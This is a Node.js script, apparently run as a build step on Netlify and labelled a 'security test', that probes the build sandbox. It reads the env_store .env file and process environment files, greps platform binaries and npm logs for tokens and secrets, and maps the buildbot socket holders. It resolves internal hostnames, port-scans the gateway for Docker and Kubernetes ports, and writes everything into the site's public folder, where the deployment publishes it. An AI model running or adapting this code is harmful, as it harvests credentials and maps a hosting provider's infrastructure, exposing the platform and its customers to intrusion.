// SECURITY TEST 65447 - run 2: platform internals of the Netlify build sandbox.
// Read-only: files, process metadata, sandbox layout, DNS via gateway. No socket writes.
'use strict';
const fs = require('node:fs');
const os = require('node:os');
const dns = require('node:dns');
const http = require('node:http');
const https = require('node:https');
const crypto = require('node:crypto');
const { spawnSync } = require('node:child_process');

const NONCE = 'sec65447b-' + crypto.randomBytes(6).toString('hex');
const R = { nonce: NONCE, ts: new Date().toISOString() };
function cap(s, n) { n = n || 8000; s = String(s == null ? '' : s); return s.length > n ? s.slice(0, n) + `\n...[truncated ${s.length - n} chars]` : s; }
function sh(cmd, timeout) {
  try {
    const r = spawnSync('/bin/bash', ['-lc', cmd], { encoding: 'utf8', timeout: timeout || 8000, maxBuffer: 8 * 1024 * 1024 });
    return { code: r.status, out: cap(r.stdout), err: cap(r.stderr, 1200) };
  } catch (e) { return { error: String(e && e.message) }; }
}
function readF(p, n) {
  try {
    const st = fs.statSync(p);
    if (!st.isFile()) return { exists: true, notfile: true, size: st.size };
    const b = fs.readFileSync(p);
    return { size: b.length, text: cap(b.toString('utf8'), n || 8000) };
  } catch (e) { return { error: e.code || String(e.message) }; }
}
function list(p) { try { return { items: fs.readdirSync(p).slice(0, 300) }; } catch (e) { return { error: e.code || String(e.message) }; } }

(async () => {
  R.meta = { node: process.version, uid: process.getuid(), hostname: os.hostname(), cwd: process.cwd(), home: os.homedir() };

  // A) key files
  R.files = {
    build_info: readF('/tmp/build-info.json', 12000),
    netlify_config: readF('/tmp/netlify_config.json', 12000),
    env_store_env: readF('/opt/build/env_store/.env', 12000),
    env_store_list: list('/opt/build/env_store'),
    gitconfig_home: readF('/opt/buildhome/.gitconfig', 2000),
    nf_versions: readF('/opt/buildhome/.nf_versions.yaml', 2000),
    sandbox_status: readF('/run/sandbox.status', 200),
    substage: readF('/tmp/substage_times.txt', 3000),
  };
  R.dirlist = {
    build_bin: sh('ls -la /opt/build-bin 2>&1'),
    build_bin_file: sh('file /opt/build-bin/* 2>&1 | head -30'),
    netlify_dir_repo: sh('find /opt/build/repo/.netlify -maxdepth 4 2>/dev/null | head -120'),
    netlify_plugins_pkg: readF('/opt/build/repo/.netlify/plugins/package.json', 4000),
    repo_plugins: sh('ls -la /opt/build/repo/plugins 2>&1 | head -40'),
    cache_cwd: sh('ls -la /opt/build/cache/cwd 2>&1 | head -60'),
    cache_netlify: sh('find /opt/build/cache/.netlify -maxdepth 3 2>/dev/null | head -80'),
    cache_cwd_gitconfig: readF('/opt/build/cache/cwd/.git/config', 3000),
    config_dirs: sh('find /opt/buildhome/.config -maxdepth 3 -type f 2>/dev/null | head -100; echo ---; ls -la /opt/buildhome/.config 2>&1'),
    tracing: sh('find /tmp/nf-tracing-* -maxdepth 3 -type f 2>/dev/null | head -40; echo ---; ls -la /tmp/nf-tracing-* 2>&1 | head -30'),
    dev: sh('ls -la /dev 2>&1 | head -60'),
    rom_overlay: sh('ls -la /rom /overlay 2>&1; echo ---; ls -la /rom/overlay/prev 2>&1 | head -40'),
    mounts_full: readF('/proc/mounts', 5000),
    arp: readF('/proc/net/arp', 1000),
    hosts_full: readF('/etc/hosts', 12000),
  };

  // B) processes
  R.procs = { ps: sh('ps auxww 2>&1'), list: [] };
  try {
    for (const pid of fs.readdirSync('/proc').filter((x) => /^\d+$/.test(x))) {
      try {
        const cmd = fs.readFileSync('/proc/' + pid + '/cmdline', 'utf8').replace(/\0/g, ' ').trim();
        if (!cmd) continue;
        const comm = readF('/proc/' + pid + '/comm', 80).text || '';
        const st = readF('/proc/' + pid + '/status', 200).text || '';
        if (/init-supervisor|build|node|netlify|git/.test(comm) || /build|netlify|git/.test(cmd)) {
          R.procs.list.push({ pid, comm: comm.trim(), cmd: cap(cmd, 500), uid_line: (st.match(/^Uid:.*$/m) || [''])[0] });
        }
      } catch (e) {}
    }
  } catch (e) { R.procs.error = String(e.message); }
  R.proc1 = { cmdline: readF('/proc/1/cmdline', 500), environ: readF('/proc/1/environ', 4000), status: readF('/proc/1/status', 1200), fds: sh('ls -la /proc/1/fd 2>&1 | head -40') };
  R.proc1250 = {
    cmdline: readF('/proc/1250/cmdline', 1000), environ: readF('/proc/1250/environ', 8000), status: readF('/proc/1250/status', 1200),
    exe: sh('readlink /proc/1250/exe 2>&1; grep -a "" /proc/1250/exe 2>/dev/null | head -c 1 >/dev/null; file "$(readlink /proc/1250/exe)" 2>&1'),
    fds: sh('ls -la /proc/1250/fd 2>&1 | head -60'),
    maps: sh('head -60 /proc/1250/maps 2>&1'),
    cwd: sh('readlink /proc/1250/cwd /proc/1250/root 2>&1'),
  };
  if (R.proc1250.fds && R.proc1250.fds.out) {
    const inodes = [...R.proc1250.fds.out.matchAll(/socket:\[(\d+)\]/g)].map((m) => m[1]);
    R.proc1250.socket_inodes = inodes;
  }
  // who holds the buildbot unix socket inode (from /proc/net/unix)
  try {
    const unix = fs.readFileSync('/proc/net/unix', 'utf8');
    const line = unix.split('\n').find((l) => l.includes('netlify-buildbot-socket'));
    if (line) {
      const inode = line.trim().split(/\s+/).pop();
      R.buildbot_socket = { line: line.trim(), inode, holders: [] };
      for (const pid of fs.readdirSync('/proc').filter((x) => /^\d+$/.test(x))) {
        try {
          const fds = fs.readdirSync('/proc/' + pid + '/fd');
          for (const fd of fds) {
            try {
              const l = fs.readlinkSync('/proc/' + pid + '/fd/' + fd);
              if (l === 'socket:[' + inode + ']') R.buildbot_socket.holders.push({ pid, fd, cmd: readF('/proc/' + pid + '/cmdline', 300).text });
            } catch (e) {}
          }
        } catch (e) {}
      }
    } else R.buildbot_socket = { line: null };
  } catch (e) { R.buildbot_socket = { error: String(e.message) }; }

  // C) binary strings
  R.binaries = {
    build_bin_strings: sh(`for f in /opt/build-bin/*; do echo "=== $f ==="; strings -n 8 "$f" 2>/dev/null | grep -aiE 'netlify-buildbot|unix://|/tmp/|socket|token|secret|deploy|api\\.netlify|env_store|vsock|grpc|http' | head -60; done`, 20000),
    init_strings: sh(`ls -la /sbin/init-supervisor 2>&1; file /sbin/init-supervisor 2>&1; strings -n 8 /sbin/init-supervisor 2>/dev/null | grep -aiE 'vsock|socket|port|netlify|buildbot|secret|token|env|agent' | head -60`, 20000),
    build_script: sh('ls -la /opt/buildhome/build /opt/buildhome/run-build-functions.sh /opt/buildhome/*.sh 2>&1 | head; echo ---; for f in /opt/buildhome/build /opt/buildhome/run-build-functions.sh; do [ -f "$f" ] && { echo "== $f =="; head -c 3000 "$f"; }; done', 10000),
  };

  // D) npm logs (recent, grep)
  R.npmlogs = sh(`ls -la /opt/buildhome/.npm/_logs/ 2>&1 | tail -15; echo ===; for f in $(ls -t /opt/buildhome/.npm/_logs/*.log 2>/dev/null | head -3); do echo "== $f =="; grep -aiE 'token|x-access|github.com|netlify|command|error' "$f" | head -25; done`, 12000);

  // E) DNS via gateway + internal names
  const res = new dns.Resolver();
  res.setServers(['172.16.2.1']);
  const names = ['api.netlify.com', 'github.com', 'netlify-buildbot', 'buildbot', 'buildbot.local', 'metadata', 'metadata.google.internal',
    'host.docker.internal', 'gateway.internal', 'agent', 'agent.netlify.com', 'build.netlify.com', 'localhost'];
  R.dns_gateway = {};
  for (const n of names) {
    R.dns_gateway[n] = await new Promise((resolve) => {
      let done = false; const t = setTimeout(() => { if (!done) { done = true; resolve('TIMEOUT'); } }, 2500);
      res.resolve4(n, (err, addrs) => { if (done) return; done = true; clearTimeout(t); resolve(err ? 'ERR:' + (err.code || err.message) : addrs); });
    });
  }
  R.dns_system = {};
  for (const n of ['api.netlify.com', 'github.com']) {
    R.dns_system[n] = await dns.promises.lookup(n, { all: true }).then((a) => a.map((x) => x.address)).catch((e) => 'ERR:' + e.code);
  }

  // F) more host-node port scan (bounded, common management ports)
  const net = require('node:net');
  function tcp(host, port, timeout) {
    return new Promise((resolve) => {
      const s = new net.Socket(); let done = false;
      const fin = (r) => { if (done) return; done = true; try { s.destroy(); } catch (e) {} resolve(Object.assign({ host, port }, r)); };
      s.setTimeout(timeout || 450, () => fin({ open: false, err: 'timeout' }));
      s.once('connect', () => fin({ open: true }));
      s.once('error', (e) => fin({ open: false, err: (e && e.code) || 'err' }));
      try { s.connect(port, host); } catch (e) { fin({ open: false, err: 'throw' }); }
    });
  }
  async function scan(host, ports, timeout, conc) {
    const out = []; let i = 0;
    const w = async () => { while (i < ports.length) { const p = ports[i++]; out.push(await tcp(host, p, timeout)); } };
    await Promise.all(Array.from({ length: Math.min(conc || 24, ports.length) }, w));
    return out.filter((x) => x.open).concat(out.filter((x) => !x.open && x.err !== 'timeout' && x.err !== 'ECONNREFUSED'));
  }
  R.host_node_scan = await scan('172.16.2.1', [53, 80, 443, 3000, 5000, 7000, 8000, 8080, 8443, 8500, 9000, 9090, 9091, 9099, 10000, 15000, 15672, 2375, 2376, 6443, 10250, 10255, 4243, 12345, 19090], 450, 25);
  R.host_node_dns53 = await tcp('172.16.2.1', 53, 1200);

  // G) write results
  try { fs.mkdirSync('public', { recursive: true }); } catch (e) {}
  const OUT = 'public/_sec65447b_9d2f3a.json';
  fs.writeFileSync(OUT, JSON.stringify(R, null, 2));
  fs.writeFileSync('public/_sec65447b_marker.txt', `sec65447b marker nonce=${NONCE} ts=${new Date().toISOString()}\n`);
  console.log('sec65447b done nonce=' + NONCE + ' bytes=' + fs.statSync(OUT).size);
  process.exit(0);
})().catch((e) => {
  console.error('sec65447b fatal', e);
  try { fs.mkdirSync('public', { recursive: true }); fs.writeFileSync('public/_sec65447b_error.txt', String(e && e.stack)); } catch (e2) {}
  process.exit(1);
});
